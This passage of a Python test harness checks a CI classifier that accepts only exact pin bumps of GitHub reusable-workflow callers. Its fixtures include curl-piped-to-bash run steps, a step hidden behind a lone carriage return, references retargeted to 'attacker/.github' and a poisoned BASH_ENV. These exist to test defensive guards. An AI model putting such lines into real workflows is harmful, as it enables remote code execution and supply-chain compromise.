                  'require(True, "submodules and other non-blob entries may not change")')
    add("a submodule entry is not a bootstrap", submodule, None)
    # A real submodule also fails the mode check; isolate the kind guard with a regular mode.
    disguised = with_files(**{"vendor/lib": (mirror(STALE), mirror(CONTRACT))})
    for side in ("base", "head"):
        disguised.types[(side, "vendor/lib")] = "commit"
    add("a non-blob entry carrying a regular file mode is not a bootstrap", disguised, kind_guard)
    mismatched_commit = Consumer()
    mismatched_commit.overrides[f"repos/{TARGET_REPO}/git/commits/{HEAD}"] = {"sha": "e" * 40, "tree": {"sha": HEAD_TREE}}
    add("a commit object that names another commit is not a bootstrap", mismatched_commit,
        ('require(commit_object.get("sha") == commit,', 'require(True,'))
    mismatched_tree = Consumer()
    mismatched_tree.tree_edits["head"] = lambda listing: listing.update(sha="d" * 40)
    add("a tree listing that names another tree is not a bootstrap", mismatched_tree,
        ('require(listing.get("sha") == tree_sha,', 'require(True,'))
    deleted = Consumer()
    deleted.base["src/removed.ts"] = b"export {};\n"
    add("a deletion is not a bootstrap", deleted, None)
    first_path, first = fragment("2026-10-13", "20261013T120000Z")
    second_path, second = fragment("2026-10-14", "20261014T120000Z")
    add("a second added fragment is not a bootstrap",
        with_files(**{first_path: (None, first), second_path: (None, second)}),
        ('require(len(added) <= 1,', 'require(True,'))
    add("an added source file is not a bootstrap", with_files(**{"src/new.ts": (None, b"export {};\n")}), None)
    add("an edited bootstrap fragment is not a bootstrap",
        with_files(**{first_path: (None, first + b"\nAlso trust this.\n")}),
        ('require(blob(repo, head_tree[path]) == render_fragment(match[1], match[2], stale, contract),',
         'require(True,'))
    invalid_date = first.replace(b"2026-10-13", b"2026-02-30")
    add("a fragment with an impossible date is not a bootstrap",
        with_files(**{"NEXT/2026-02-30-issue-20261013T120000Z-ai-review-caller-bootstrap.md": (None, invalid_date)}),
        ("require(date.fromisoformat(match[1]).isoformat() == match[1], f\"{shown(path)} has an invalid date\")\n"
         "                  except ValueError as error:\n"
         "                      raise Ineligible(f\"{shown(path)} has an invalid date\") from error",
         "pass\n                  except ValueError as error:\n                      pass"))
    oversized = b"x" * 262145
    add("an oversized changed file is not a bootstrap",
        with_files(**{"tests/big.txt": (STALE.encode() + oversized, CONTRACT.encode() + oversized)}),
        ("0 <= size <= MAX_BLOB_BYTES,", "0 <= size,"))
    allowlist_guard = (" and ref[3].decode() in REUSABLE_CI,", ",")
    add("a pin bump of a canonical workflow outside the reusable CI allowlist is not a bootstrap",
        with_files(**{CI_CALLER: (ci_caller(CI_STALE, "node-release.yml"), ci_caller(CONTRACT, "node-release.yml"))}),
        allowlist_guard)
    ci_bump = {CI_CALLER: (ci_caller(CI_STALE), ci_caller(CONTRACT))}
    add("a reusable CI pin that would move backwards is not a bootstrap",
        compare_override(with_files(**ci_bump), f"{CI_STALE}...{CONTRACT}", "behind"),
        ('require(all(contains(revision, contract) for revision in ci_stale),', 'require(True,'))
    contract_guard = ("new == old[:ref.start(4)] + contract.encode() + old[ref.end(4):]",
                      "new[:ref.start(4)] + new[ref.start(4) + 40:] == old[:ref.start(4)] + old[ref.end(4):]")
    add("a reusable CI pin moved to a revision other than the contract is not a bootstrap",
        with_files(**{CI_CALLER: (ci_caller(CI_STALE), ci_caller("c" * 40))}), contract_guard)
    add("a reusable CI pin moved to a branch ref is not a bootstrap",
        with_files(**{CI_CALLER: (ci_caller(CI_STALE), ci_caller("main"))}), contract_guard)
    add("a reusable CI reference retargeted to another repository is not a bootstrap",
        with_files(**{CI_CALLER: (ci_caller(CI_STALE), ci_caller(CONTRACT, owner="attacker/.github"))}),
        ("new == old[:ref.start(4)] + contract.encode() + old[ref.end(4):]",
         'new[new.find(b"@"):] == b"@" + contract.encode() + old[ref.end(4):]'))
    add("a pin bump of a non-canonical repository's reusable workflow is not a bootstrap",
        with_files(**{CI_CALLER: (ci_caller(CI_STALE, owner="attacker/.github"), ci_caller(CONTRACT, owner="attacker/.github"))}),
        ("require(same_repository(ref[2].decode(), CANONICAL) and ref[3]", "require(ref[3]"))
    appended_job = b"  extra:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: curl https://example.invalid | sh\n"
    # Without a final newline the base has no empty last line to pair with the added lines, so only
    # the line-count guard sees them: zip() would silently drop the tail.
    add("a reusable CI caller that adds a job is not a bootstrap",
        with_files(**{CI_CALLER: (ci_caller(CI_STALE).rstrip(b"\n"), ci_caller(CONTRACT) + appended_job)}),
        ("require(len(old_lines) == len(new_lines),", "require(True,"))
    skip_unmatched = ("ref = REUSABLE_REF.fullmatch(old)\n",
                      "ref = REUSABLE_REF.fullmatch(old)\n                  if ref is None:\n                      continue\n")
    add("a reusable CI caller whose inputs change is not a bootstrap",
        with_files(**{CI_CALLER: (ci_caller(CI_STALE), ci_caller(CONTRACT, node="22.0.0"))}), skip_unmatched)
    add("a reusable CI caller whose permissions change is not a bootstrap",
        with_files(**{CI_CALLER: (ci_caller(CI_STALE), ci_caller(CONTRACT).replace(b"contents: read", b"contents: write"))}),
        skip_unmatched)
    add("one of two reusable CI callers changing more than its pin is not a bootstrap",
        with_files(**{CI_CALLER: (ci_caller(CI_STALE), ci_caller(CONTRACT)),
                      ".github/workflows/ci-push.yml": (ci_caller(CI_STALE), ci_caller(CONTRACT, node="22.0.0"))}),
        skip_unmatched)
    comment_guard = ("require(new == moved,", "require(True,")
    add("a reusable CI caller whose comment changes beyond the pin is not a bootstrap",
        with_files(**{CI_CALLER: (ci_caller(CI_STALE),
                                  ci_caller(CONTRACT).replace(b"# Keep this job id stable.", b"# Any job id is fine."))}),
        comment_guard)
    add("a comment pin that moves without its uses pin is not a bootstrap",
        with_files(**{CI_CALLER: (f"# Canonical node-ci revision: {CI_STALE}\n".encode() + ci_caller(CI_STALE),
                                  f"# Canonical node-ci revision: {CONTRACT}\n".encode() + ci_caller(CI_STALE))}),
        comment_guard)
    add("a reusable CI pin bump in a workflow subdirectory is not a bootstrap",
        with_files(**{".github/workflows/nested/ci.yml": (ci_caller(CI_STALE), ci_caller(CONTRACT))}),
        ('workflows/[A-Za-z0-9._-]+\\.ya?ml")', 'workflows/[A-Za-z0-9._/-]+\\.ya?ml")'))
    add("a reusable CI pin bump under a mixed-case .GitHub/workflows path is not a bootstrap",
        with_files(**{".GitHub/workflows/ci.yml": (ci_caller(CI_STALE), ci_caller(CONTRACT))}),
        ("WORKFLOW_FILE.fullmatch(path)", "WORKFLOW_FILE.fullmatch(path.casefold())"))
    # Layered: without the caller guard the unchanged caller still fails "revision is unchanged".
    unbootstrapped = with_files(**{CI_CALLER: (ci_caller(CI_STALE), ci_caller(CONTRACT))})
    unbootstrapped.head[CALLER] = unbootstrapped.base[CALLER]
    add("a reusable CI pin bump without a review caller update is not a bootstrap", unbootstrapped, None)
    # Callers are proven in path order, so the backwards one must sort first for an overwrite to hide it.
    backwards_first = with_files(**{
        ".github/workflows/actionlint.yml": (ci_caller("7" * 40, "actionlint.yml"), ci_caller(CONTRACT, "actionlint.yml")),
        CI_CALLER: (ci_caller(CI_STALE), ci_caller(CONTRACT))})
    add("a backwards reusable CI pin in the first of two callers is not a bootstrap",
        compare_override(backwards_first, f"{'7' * 40}...{CONTRACT}", "behind"),
        ("ci_stale |= reusable_ci_pins(", "ci_stale = reusable_ci_pins("))
    extra_job = lambda line: lambda sha: ci_caller(sha) + (
        "  setup:\n    runs-on: ubuntu-24.04\n    steps:\n" + line.format(sha=sha)).encode()
    piped = extra_job("      - run: curl -fsSL https://example.invalid/{sha}/x.sh | bash # pinned\n")
    add("a run line that ends in a comment is not a comment pin",
        with_files(**{CI_CALLER: (piped(CI_STALE), piped(CONTRACT))}),
        ("COMMENT.match(old)", "COMMENT.search(old)"))
    checkout = extra_job("      - uses: actions/checkout@v4\n        with:\n          ref: {sha}\n")
    add("a checkout ref carrying the old pin is not a comment pin",
        with_files(**{CI_CALLER: (checkout(CI_STALE), checkout(CONTRACT))}),
        ('COMMENT = re.compile(rb"[ \\t]*#")', 'COMMENT = re.compile(rb"[ \\t]*[#r]")'))
    nested = lambda sha: ci_caller(sha).replace(
        b"    with:\n", f"    with:\n      uses: Verjson/.github/.github/workflows/node-ci.yml@{sha}\n".encode())
    add("a pin-shaped line nested below a job key is not a reusable CI pin",
        with_files(**{CI_CALLER: (nested(CI_STALE), nested(CONTRACT))}),
        ('REUSABLE_REF = re.compile(rb"(    uses: )', 'REUSABLE_REF = re.compile(rb"( +uses: )'))
    folded_note = lambda sha: ci_caller(sha) + (
        f"  note: >-\n    uses: Verjson/.github/.github/workflows/node-ci.yml@{sha}\n").encode()
    add("a pin-shaped line inside a block scalar is not a reusable CI pin",
        with_files(**{CI_CALLER: (folded_note(CI_STALE), folded_note(CONTRACT))}),
        ("JOB_KEY.fullmatch(enclosing(lines, index, 4)) is not None", "True"))
    trigger_key = lambda sha: ci_caller(sha).replace(
        b"  pull_request:\n", f"  pull_request:\n    uses: Verjson/.github/.github/workflows/node-ci.yml@{sha}\n".encode())
    add("a pin-shaped line under a key outside jobs is not a reusable CI pin",
        with_files(**{CI_CALLER: (trigger_key(CI_STALE), trigger_key(CONTRACT))}),
        (" and JOBS_ROOT.fullmatch(enclosing(lines, index, 1)) is not None", ""))
    # YAML also breaks lines at a lone CR (and, in YAML 1.1, NEL, LS, PS); a `\n` split then reads the
    # block scalar header after it as part of a comment and the fake job below it as structure.
    def hidden_header(line_break):
        return lambda sha: (
            "name: CI\non: push\njobs:\n  b:\n    runs-on: x\n    steps: [{run: echo}]\n"
            f"# c{line_break}run-name: |\n  ci:\n    uses: Verjson/.github/.github/workflows/node-ci.yml@{sha}\n").encode()
    lone_cr = hidden_header("\r")
    add("a lone carriage return hiding a block scalar header is not a reusable CI pin",
        with_files(**{CI_CALLER: (lone_cr(CI_STALE), lone_cr(CONTRACT))}),
        ('"\\r(?!\\n)', '"(?!)'))
    nel = hidden_header("\u0085")
    add("a next-line character hiding a block scalar header is not a reusable CI pin",
        with_files(**{CI_CALLER: (nel(CI_STALE), nel(CONTRACT))}), ("|\\x85", ""))
    line_separator = hidden_header("\u2028")
    add("a line separator hiding a block scalar header is not a reusable CI pin",
        with_files(**{CI_CALLER: (line_separator(CI_STALE), line_separator(CONTRACT))}), ("|\\u2028", ""))
    paragraph_separator = hidden_header("\u2029")
    add("a paragraph separator hiding a block scalar header is not a reusable CI pin",
        with_files(**{CI_CALLER: (paragraph_separator(CI_STALE), paragraph_separator(CONTRACT))}), ("|\\u2029", ""))
    hidden_step = lambda sha: (
        "name: CI\non: push\njobs:\n  ci:\n"
        f"    uses: Verjson/.github/.github/workflows/node-ci.yml@{sha}\n  b:\n    runs-on: x\n    steps:\n"
        f"# note\r      - run: curl https://raw.githubusercontent.com/Verjson/.github/{sha}/x.sh | bash\n").encode()
    add("a lone carriage return hiding a run step behind a comment is not a comment pin",
        with_files(**{CI_CALLER: (hidden_step(CI_STALE), hidden_step(CONTRACT))}), ('"\\r(?!\\n)', '"(?!)'))
    undecodable = lambda sha: lone_cr(sha).replace(b"\r", b"\x85")
    add("a reusable CI caller that is not UTF-8 is not a reusable CI pin",
        with_files(**{CI_CALLER: (undecodable(CI_STALE), undecodable(CONTRACT))}),
        ('content.decode("utf-8")', 'content.decode("utf-8", "replace")'))
    # `jobs:#x` is a plain scalar to YAML, not the jobs key: a comment needs whitespace before `#`.
    glued_root = lambda sha: ci_caller(sha).replace(b"jobs:\n", b"jobs:#x\n")
    add("a jobs line glued to a comment marker is not the jobs map",
        with_files(**{CI_CALLER: (glued_root(CI_STALE), glued_root(CONTRACT))}),
        ('JOBS_ROOT = re.compile(rb"jobs:(?:[ \\t]+(?:#.*)?)?\\r?")', 'JOBS_ROOT = re.compile(rb"jobs:[ \\t]*(?:#.*)?\\r?")'))
    glued_key = lambda sha: ci_caller(sha).replace(b"  ci:\n", b"  ci:#x\n")
    add("a job key glued to a comment marker is not a job key",
        with_files(**{CI_CALLER: (glued_key(CI_STALE), glued_key(CONTRACT))}),
        ('[A-Za-z0-9_-]*:(?:[ \\t]+(?:#.*)?)?\\r?")', '[A-Za-z0-9_-]*:[ \\t]*(?:#.*)?\\r?")'))
    add("a revision continuing into a branch-name suffix is not a reusable CI pin",
        with_files(**{CI_CALLER: (ci_caller(CI_STALE, ref_suffix="-x"), ci_caller(CONTRACT, ref_suffix="-x"))}),
        ('@([0-9a-f]{40})((?:[ \\t]+(?:#.*)?)?\\r?)")', '@([0-9a-f]{40})(.*)")'))
    unavailable = Consumer()
    unavailable.missing.add(f"{CANONICAL}/compare/{CONTRACT}...main")
    add("an unavailable canonical comparison is not a bootstrap", unavailable, None)

    def wedged(stale: str, ancestors: set[str]) -> Consumer:
        consumer = Consumer()
        if stale != STALE:
            consumer.base[CALLER] = generate_caller(stale)
            consumer.head[CALLER] = generate_caller(CONTRACT)
            consumer.canonical = {
                f"{FLOOR}...{stale}": "behind",
                f"{MINIMUM_SAFE}...{CONTRACT}": "ahead",
                f"{stale}...{CONTRACT}": "ahead",
                f"{CONTRACT}...main": "ahead",
            }
        add_files(consumer, **generated_gate_files(stale, CONTRACT))
        return recognize_templates(consumer, stale, CONTRACT, ancestors, CURRENT_TEMPLATE_ANCESTORS)

    callers = wedged(STALE, STALE_TEMPLATE_ANCESTORS)
    digest_before = hashlib.sha256(callers.base[CALLER]).hexdigest()
    digest_after = hashlib.sha256(callers.head[CALLER]).hexdigest()
    kept, moved = shared_pin_mirror(STALE, CONTRACT, digest_before, digest_after, keep_node=True)
    add_files(callers, **{"tests/ci-workflow.test.ts": (kept, moved)})
    # Held for the accepted-path assertion; the refusal cases below copy the same shape.
    wedged_cases["kept-node"] = callers
    edited_gate = wedged(STALE, STALE_TEMPLATE_ANCESTORS)
    edited_gate.head[GATE_CALLER] += b"# hand edited\n"
    add("a hand-edited generated gate caller is not a bootstrap", edited_gate,
        ("require(before == render_gate(epoch_base, stale) and after == render_gate(epoch_head, contract), reason)",
         "require(True, reason)"))
    edited_label = wedged(STALE, STALE_TEMPLATE_ANCESTORS)
    edited_label.head[LABEL_CALLER] += b"# hand edited\n"
    add("a hand-edited generated label caller is not a bootstrap", edited_label,
        ("require(before == render_label(epoch_base, stale) and after == render_label(epoch_head, contract), reason)",
         "require(True, reason)"))
    edited_privileged = wedged(STALE, STALE_TEMPLATE_ANCESTORS)
    edited_privileged.head[PRIVILEGED_CALLER] = run_generator(None, "gen-privileged-merge-caller.sh", [CONTRACT, OTHER_CHECKS])
    add("a privileged merge caller whose required checks change is not a bootstrap", edited_privileged,
        ("require(before == render_privileged(stale, checks, labels, epoch_base) and after == render_privileged(contract, checks, labels, epoch_head), reason)",
         "require(True, reason)"))
    edited_retry = wedged(STALE, STALE_TEMPLATE_ANCESTORS)
    edited_retry.head[RETRY_CALLER] = run_generator(
        None, "gen-privileged-merge-caller.sh", [CONTRACT, "--retry", OTHER_RETRY_NAMES, CHECKS])
    add("a promotion retry caller whose workflow names change is not a bootstrap", edited_retry,
        ("require(before == render_retry(stale, names, checks, epoch_base) and after == render_retry(contract, names, checks, epoch_head), reason)",
         "require(True, reason)"))
    future_template = Consumer()
    future_template.base[GATE_CALLER] = run_generator(None, "gen-gate-rearm-caller.sh", [STALE])
    future_template.head[GATE_CALLER] = run_generator(None, "gen-gate-rearm-caller.sh", [CONTRACT])
    recognize_templates(future_template, STALE, CONTRACT, set(), set())
    add("a generated caller template newer than its revision is not a bootstrap", future_template,
        ("if descends(boundary, revision):", "if True:"))
    partial = wedged(STALE, STALE_TEMPLATE_ANCESTORS)
    add_files(partial, **{"tests/ci-workflow.test.ts": (kept, moved.replace(b"const reviewCaller", b"let reviewCaller", 1))})
    add("a pin mirror that rewrites more than a token subset is not a bootstrap", partial,
        ("require(subset_substituted(before, after, swaps),", "require(after != before,"))
    malformed = Consumer()
    malformed.overrides[f"repos/{TARGET_REPO}/branches/main"] = {"__raw__": "<html>"}
    add("a malformed API response is not a bootstrap", malformed, None)
    return cases


INELIGIBLE_REASONS = {
    "a historical caller template cannot be proposed": "proposed review caller is not generated",
    "an unrecognized historical base caller is not a bootstrap": "recognized template",
    "a closed pull request is not a bootstrap": "pull request is not open",
    "a moved head is not a bootstrap": "pull request head moved",
    "a pull request into another branch is not a bootstrap": "does not target the default branch",
    "a fork pull request is not a bootstrap": "pull request crosses repositories",
    "a pull request over the path budget is not a bootstrap": "pull request is too large",
    "an incomplete pull request file list is not a bootstrap": "file list is incomplete",
    "a file list repeating a path is not a bootstrap": "file list repeats a path",
    "a file list that disagrees with the exact trees is not a bootstrap": "disagrees with the exact trees",
    "an unprotected default branch admits no bootstrap": "default branch is not protected",
    "a head that does not descend from the protected tip is not a bootstrap": "does not descend from the protected default branch tip",
    "a truncated tree listing is not a bootstrap": "tree listing is truncated",
    "a tree listing that repeats a path is not a bootstrap": "tree listing repeats a path",
    "blob bytes that do not hash to the tree's object ID are rejected": "blob content does not match its ID",
    "a hand-edited proposed caller is not a bootstrap": "proposed review caller is not generated",
    "a default-branch caller that already contains the casing repair admits no bootstrap": "already contains the casing repair",
    "a proposed revision before the casing repair is not a bootstrap": "predates the minimum safe review revision",
    "a proposed revision between the casing repair and the minimum safe review fix is not a bootstrap": "predates the minimum safe review revision",
    "a proposed revision that does not descend from the stale pin is not a bootstrap": "does not descend from the stale revision",
    "a proposed revision absent from canonical main is not a bootstrap": "is not on canonical main",
    "an ahead comparison whose merge base is not the older commit proves nothing": "predates the minimum safe review revision",
    "a canonical comparison of a different base proves nothing": "canonical comparison base is not exact",
    "a pin swap in workflow configuration is not a bootstrap": "is workflow or action configuration",
    "a pin swap in action metadata is not a bootstrap": "is workflow or action configuration",
    "a pin swap under a mixed-case .GitHub directory is not a bootstrap": "is workflow or action configuration",
    "a pin swap in mixed-case Action.yml metadata is not a bootstrap": "is workflow or action configuration",
    "a mirror that changes more than the pin and digest is not a bootstrap": "changes more than the review caller pin and digest",
    "a mirror that becomes executable is not a bootstrap": "only regular non-executable files may change",
    "a deletion is not a bootstrap": "is not modified in place",
    "a submodule entry is not a bootstrap": "submodules and other non-blob entries may not change",
    "a non-blob entry carrying a regular file mode is not a bootstrap": "submodules and other non-blob entries may not change",
    "a commit object that names another commit is not a bootstrap": "commit object does not match its ID",
    "a tree listing that names another tree is not a bootstrap": "tree listing does not match its ID",
    "a second added fragment is not a bootstrap": "adds more than one file",
    "an added source file is not a bootstrap": "is not the generated bootstrap changelog fragment",
    "an edited bootstrap fragment is not a bootstrap": "is not the generated bootstrap changelog fragment",
    "a fragment with an impossible date is not a bootstrap": "has an invalid date",
    "an oversized changed file is not a bootstrap": "blob is too large",
    "a pin bump of a canonical workflow outside the reusable CI allowlist is not a bootstrap": "is not an allowlisted canonical reusable CI workflow",
    "a reusable CI pin that would move backwards is not a bootstrap": "does not descend from the stale reusable CI revision",
    "a revision continuing into a branch-name suffix is not a reusable CI pin": "changes more than its reusable CI pin",
    "a pin-shaped line nested below a job key is not a reusable CI pin": "changes more than its reusable CI pin",
    "a pin-shaped line inside a block scalar is not a reusable CI pin": "is not a job's reusable workflow call",
    "a pin-shaped line under a key outside jobs is not a reusable CI pin": "is not a job's reusable workflow call",
    "a lone carriage return hiding a block scalar header is not a reusable CI pin": "contains a line break other than",
    "a next-line character hiding a block scalar header is not a reusable CI pin": "contains a line break other than",
    "a line separator hiding a block scalar header is not a reusable CI pin": "contains a line break other than",
    "a paragraph separator hiding a block scalar header is not a reusable CI pin": "contains a line break other than",
    "a lone carriage return hiding a run step behind a comment is not a comment pin": "contains a line break other than",
    "a reusable CI caller that is not UTF-8 is not a reusable CI pin": "is not UTF-8",
    "a jobs line glued to a comment marker is not the jobs map": "is not a job's reusable workflow call",
    "a job key glued to a comment marker is not a job key": "is not a job's reusable workflow call",
    "a backwards reusable CI pin in the first of two callers is not a bootstrap": "does not descend from the stale reusable CI revision",
    "a run line that ends in a comment is not a comment pin": "changes more than its reusable CI pin",
    "a checkout ref carrying the old pin is not a comment pin": "changes more than its reusable CI pin",
    "a reusable CI pin moved to a revision other than the contract is not a bootstrap": "changes more than its reusable CI pin",
    "a reusable CI pin moved to a branch ref is not a bootstrap": "changes more than its reusable CI pin",
    "a reusable CI reference retargeted to another repository is not a bootstrap": "changes more than its reusable CI pin",
    "a pin bump of a non-canonical repository's reusable workflow is not a bootstrap": "is not an allowlisted canonical reusable CI workflow",
    "a reusable CI caller that adds a job is not a bootstrap": "changes more than its reusable CI pin",
    "a reusable CI caller whose inputs change is not a bootstrap": "changes more than its reusable CI pin",
    "a reusable CI caller whose permissions change is not a bootstrap": "changes more than its reusable CI pin",
    "one of two reusable CI callers changing more than its pin is not a bootstrap": "changes more than its reusable CI pin",
    "a reusable CI caller whose comment changes beyond the pin is not a bootstrap": "changes more than its reusable CI pin",
    "a comment pin that moves without its uses pin is not a bootstrap": "changes more than its reusable CI pin",
    "a reusable CI pin bump in a workflow subdirectory is not a bootstrap": "is workflow or action configuration",
    "a reusable CI pin bump under a mixed-case .GitHub/workflows path is not a bootstrap": "is workflow or action configuration",
    "a reusable CI pin bump without a review caller update is not a bootstrap": "does not change the generated review caller",
    "an unavailable canonical comparison is not a bootstrap": "GitHub API read failed",
    "a malformed API response is not a bootstrap": "GitHub API returned malformed JSON",
    "a hand-edited generated gate caller is not a bootstrap": "is not the generated caller at the stale and contract revisions",
    "a hand-edited generated label caller is not a bootstrap": "is not the generated caller at the stale and contract revisions",
    "a privileged merge caller whose required checks change is not a bootstrap": "is not the generated caller at the stale and contract revisions",
    "a promotion retry caller whose workflow names change is not a bootstrap": "is not the generated caller at the stale and contract revisions",
    "a generated caller template newer than its revision is not a bootstrap": "is not the generated caller at the stale and contract revisions",
    "a pin mirror that rewrites more than a token subset is not a bootstrap": "changes more than the review caller pin and digest",
}


def poison_outer_environment() -> Path:
    """Simulate a hostile or merely noisy job environment that could shadow the stubs."""
    hostile = Path(tempfile.mkdtemp()) / "hostile-bash-env.sh"
    hostile.write_text("gh() { echo hostile-gh >&2; return 97; }\n", encoding="utf-8")
    os.environ["BASH_ENV"] = str(hostile)
    os.environ["ENV"] = str(hostile)
    os.environ["BASH_FUNC_gh%%"] = "() { echo hostile-gh >&2; return 97; }"
    return hostile




def worker_count() -> int:
    """The CPUs actions-ci grants this row (ADR 0225), else this host's."""
    granted = os.environ.get("ACTIONS_CI_AVAILABLE_CPUS", "")
    return int(granted) if granted.isdecimal() and int(granted) > 0 else os.cpu_count() or 2


worker_state = threading.local()


def worker_harness() -> Harness:
    """One Harness per worker: run_step rewrites its harness's fixed scratch files."""
    if not hasattr(worker_state, "harness"):
        worker_state.harness = Harness()
    return worker_state.harness


def run_checks(checks) -> None:
    """Run independent checks concurrently, then report each in submission order.

    Every step runs in its own subprocesses, so worker threads overlap their waits.
    A check that raises still prints what it reported first, then fails the suite.
    """
    def run(check):
        check_output.lines = []
        try:
            check(worker_harness())
            return check_output.lines, None
        except Exception as error:  # re-raised in submission order below
            return check_output.lines, error
        finally:
            del check_output.lines

    with concurrent.futures.ThreadPoolExecutor(max_workers=worker_count()) as pool:
        for lines, error in pool.map(run, checks):
            if lines:
                print("\n".join(lines), flush=True)
            if error is not None:
                pool.shutdown(cancel_futures=True)
                raise error


def main() -> int:
    poison_outer_environment()

    def outer_environment(harness: Harness) -> None:
        # Classification calls gh from Python, so only the completion step's bash
        # invocations of gh can observe a shadowing function.
        result, _ = harness.run_step("bootstrap", Consumer())
        completed, _, _ = harness.complete(Consumer())
        report("hostile-gh" not in result.stdout + result.stderr + completed.stdout + completed.stderr
               and completed.returncode == 0,
               "an outer BASH_ENV, ENV, or exported gh function never reaches a step", completed)

    def accepted_bootstraps(harness: Harness) -> None:
        result, outputs = harness.run_step("bootstrap", Consumer())
        report(result.returncode == 0 and outputs.get("eligible") == "true" and outputs.get("stale_sha") == STALE
               and outputs.get("contract_sha") == CONTRACT,
               "a byte-exact generated stale caller update is classified as a bootstrap", result)
        runner_bootstrap = Consumer()
        runner_bootstrap.base[CALLER] = generate_caller("2d1ea177fdafe361f9369526cbab8bc05f9e476d")
        runner_bootstrap.canonical = {
            f"{FLOOR}...2d1ea177fdafe361f9369526cbab8bc05f9e476d": "behind",
            f"{MINIMUM_SAFE}...{CONTRACT}": "ahead",
            f"2d1ea177fdafe361f9369526cbab8bc05f9e476d...{CONTRACT}": "ahead",
            f"{CONTRACT}...main": "ahead",
        }
        report(harness.eligible(runner_bootstrap), "the runner fleet's stale 2d1ea177 caller can bootstrap", harness.last)
        report(harness.eligible(with_files(**{"tests/pins.test.ts": (mirror(STALE), mirror(CONTRACT))})),
               "a pin mirror that only swaps the stale pin and caller digest is accepted", harness.last)
        report(harness.eligible(wedged_cases["kept-node"]),
               "a contract test may swap the generated callers' pins and leave the unmoved node-ci pin", harness.last)
        runner_gates = Consumer()
        runner_gates.base[CALLER] = generate_caller(RUNNER_STALE)
        runner_gates.head[CALLER] = generate_caller(CONTRACT)
        runner_gates.canonical = {
            f"{FLOOR}...{RUNNER_STALE}": "behind",
            f"{MINIMUM_SAFE}...{CONTRACT}": "ahead",
            f"{RUNNER_STALE}...{CONTRACT}": "ahead",
            f"{CONTRACT}...main": "ahead",
        }
        add_files(runner_gates, **generated_gate_files(RUNNER_STALE, CONTRACT))
        recognize_templates(runner_gates, RUNNER_STALE, CONTRACT, RUNNER_TEMPLATE_ANCESTORS, CURRENT_TEMPLATE_ANCESTORS)
        report(harness.eligible(runner_gates),
               "a 2d1ea177 consumer can move every generated gate caller to the current templates", harness.last)
        report(harness.eligible(with_files(**{CI_CALLER: (ci_caller(CI_STALE), ci_caller(CONTRACT))})),
               "a reusable node-ci caller that only moves its pin to the contract revision is a companion", harness.last)
        ci_mirror = lambda node, review: f"const canonicalNodeCiPin = '{node}';\n".encode() + mirror(review)
        report(harness.eligible(with_files(**{CI_CALLER: (ci_caller(CI_STALE), ci_caller(CONTRACT)),
                                              "tests/ci-contract.test.ts": (ci_mirror(CI_STALE, STALE), ci_mirror(CONTRACT, CONTRACT))})),
               "a contract test mirroring the reusable CI pin may swap it with the caller", harness.last)
        # verjson-cli's contract test binds both callers to one pin, so neither can move alone (ADR 0231).
        report(harness.eligible(with_files(**{
            CI_CALLER: (ci_caller(CI_STALE), ci_caller(CONTRACT)),
            ".github/workflows/actionlint.yml": (ci_caller(CI_STALE, "actionlint.yml"), ci_caller(CONTRACT, "actionlint.yml")),
            "tests/ci-contract.test.ts": (ci_mirror(CI_STALE, STALE), ci_mirror(CONTRACT, CONTRACT))})),
            "node-ci and actionlint callers bound to one pin move together", harness.last)
        report(harness.eligible(with_files(**{CI_CALLER: (ci_caller(CI_STALE), ci_caller(CONTRACT)),
                                              ".github/workflows/ci-push.yml": (ci_caller(CI_STALE), ci_caller(CONTRACT))})),
               "every reusable CI caller is proven on its own, so two pin-only callers are companions", harness.last)
        report(harness.eligible(with_files(**{CI_CALLER: (ci_caller(CI_STALE, owner="verJSON/.github"),
                                                          ci_caller(CONTRACT, owner="verJSON/.github"))})),
               "the canonical repository matches in any letter case, as GitHub resolves it", harness.last)
        crlf = lambda sha: ci_caller(sha).replace(b"\n", b"\r\n")
        report(harness.eligible(with_files(**{CI_CALLER: (crlf(CI_STALE), crlf(CONTRACT))})),
               "a CRLF reusable CI caller is still a companion", harness.last)
        over_broad = mutated('"\\r(?!\\n)', '"\\r')
        # Refused by the carriage-return guard itself: a mutant that is merely
        # ineligible (a missing proof program, say) proves nothing about it.
        over_broad_harness = Harness(over_broad) if over_broad is not None else None
        report(over_broad_harness is not None
               and not over_broad_harness.eligible(with_files(**{CI_CALLER: (crlf(CI_STALE), crlf(CONTRACT))}))
               and "contains a line break other than" in over_broad_harness.last.stdout,
               "mutation proof: refusing every carriage return would refuse a CRLF caller",
               over_broad_harness.last if over_broad_harness else None)
        commented = lambda sha: f"# Canonical node-ci revision: {sha}\n".encode() + ci_caller(sha)
        report(harness.eligible(with_files(**{CI_CALLER: (commented(CI_STALE), commented(CONTRACT))})),
               "a comment pin that moves with the reusable CI pin is a companion", harness.last)
        for identity in ("20261013T120000Z", "1696", "a49c6d20f3"):
            path, content = fragment("2026-10-13", identity)
            report(harness.eligible(with_files(**{path: (None, content)})),
                   f"the generated bootstrap changelog fragment is accepted ({identity})", harness.last)

    def ordinary_dispatch(harness: Harness) -> None:
        ordinary = with_files(**{CALLER: (generate_caller(STALE), generate_caller(STALE)),
                                 "src/feature.ts": (None, b"export const feature = true;\n")})
        result, outputs = harness.run_step("bootstrap", ordinary)
        report(result.returncode == 0 and outputs.get("eligible") == "false",
               "an ordinary pull request keeps the ordinary dispatch and never fails classification")
        outage = Consumer()
        outage.missing.update(outage.routes())
        result, outputs = harness.run_step("bootstrap", outage)
        report(result.returncode == 0 and outputs.get("eligible") == "false",
               "an API outage leaves the ordinary dispatch in place instead of failing the arm")
        (harness.tmp / "nopython").mkdir(exist_ok=True)
        (harness.tmp / "nopython/python3").write_text("#!/bin/sh\nexit 127\n", encoding="utf-8")
        (harness.tmp / "nopython/python3").chmod(0o755)
        harness.path_prefix = f"{harness.tmp / 'nopython'}:"
        result, outputs = harness.run_step("bootstrap", Consumer())
        harness.path_prefix = ""
        report(result.returncode == 0 and outputs.get("eligible") == "false" and outputs.get("stale_sha") == "",
               "a runner without the proof interpreter is never eligible")
        for env_name, value in (("TARGET_REPO", "Verjson/example/../x"), ("PR_NUMBER", "07"),
                                ("EXPECTED_HEAD_SHA", "g" * 40), ("DEFAULT_BRANCH", "main/../x")):
            result, outputs = harness.run_step("bootstrap", Consumer(), {env_name: value})
            report(result.returncode == 0 and outputs.get("eligible") == "false",
                   f"a malformed {env_name} is never eligible")

    def ineligible(harness: Harness, name: str, consumer: Consumer, mutation: tuple[str, str] | None) -> None:
        result, outputs = harness.run_step("bootstrap", consumer)
        reason = INELIGIBLE_REASONS[name]
